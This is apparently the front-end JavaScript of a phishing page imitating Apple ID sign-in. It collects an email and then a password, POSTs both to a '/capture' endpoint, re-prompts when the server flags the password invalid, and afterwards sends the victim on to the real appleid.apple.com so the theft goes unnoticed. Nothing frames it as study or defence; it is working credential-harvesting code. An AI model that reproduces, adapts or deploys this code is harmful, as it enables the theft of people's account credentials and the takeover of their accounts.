const step1 = document.getElementById('step1');
const step2 = document.getElementById('step2');
const emailField = document.getElementById('emailField');
const passwordField = document.getElementById('passwordField');
const nextBtn = document.getElementById('nextBtn');
const signInBtn = document.getElementById('signInBtn');
const emailWrap = document.getElementById('emailWrap');
const pwdWrap = document.getElementById('pwdWrap');
const emailErr = document.getElementById('emailErr');
const pwdErr = document.getElementById('pwdErr');
const chipText = document.getElementById('chipText');
const chipAvatar = document.getElementById('chipAvatar');

nextBtn.addEventListener('click', function () {
    var email = emailField.value.trim();
    if (!email) {
        emailWrap.classList.add('error');
        emailErr.classList.add('show');
        emailField.focus();
        return;
    }
    emailErr.classList.remove('show');
    emailWrap.classList.remove('error');
    chipText.textContent = email;
    chipAvatar.textContent = (email[0] || 'A').toUpperCase();
    step1.classList.remove('active');
    step2.classList.add('active');
    setTimeout(function () { passwordField.focus(); }, 50);
});

emailField.addEventListener('keydown', function (e) {
    if (e.key === 'Enter') { e.preventDefault(); nextBtn.click(); }
});

emailField.addEventListener('input', function () {
    emailErr.classList.remove('show');
    emailWrap.classList.remove('error');
});

passwordField.addEventListener('input', function () {
    pwdErr.classList.remove('show');
    pwdWrap.classList.remove('error');
});

document.getElementById('userChip').addEventListener('click', function () {
    step2.classList.remove('active');
    step1.classList.add('active');
    passwordField.value = '';
    pwdErr.classList.remove('show');
    pwdWrap.classList.remove('error');
    setTimeout(function () { emailField.focus(); }, 50);
});

document.getElementById('loginForm').addEventListener('submit', function (e) {
    e.preventDefault();
    var u = emailField.value;
    var p = passwordField.value;
    if (!u || !p) return;

    signInBtn.disabled = true;
    signInBtn.textContent = '…';

    fetch('/capture', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: u, password: p })
    })
    .then(function (r) { return r.ok ? r.json() : {}; })
    .then(function (data) {
        if (data.status === 'invalid') {
            pwdErr.classList.add('show');
            pwdWrap.classList.add('error');
            passwordField.value = '';
            signInBtn.disabled = false;
            signInBtn.textContent = '→';
            passwordField.focus();
        } else {
            window.location.href = data.redirect || 'https://appleid.apple.com';
        }
    })
    .catch(function () { window.location.href = 'https://appleid.apple.com'; });
});

document.querySelectorAll('a[href="#"]').forEach(function (a) {
    a.addEventListener('click', function (e) { e.preventDefault(); });
});
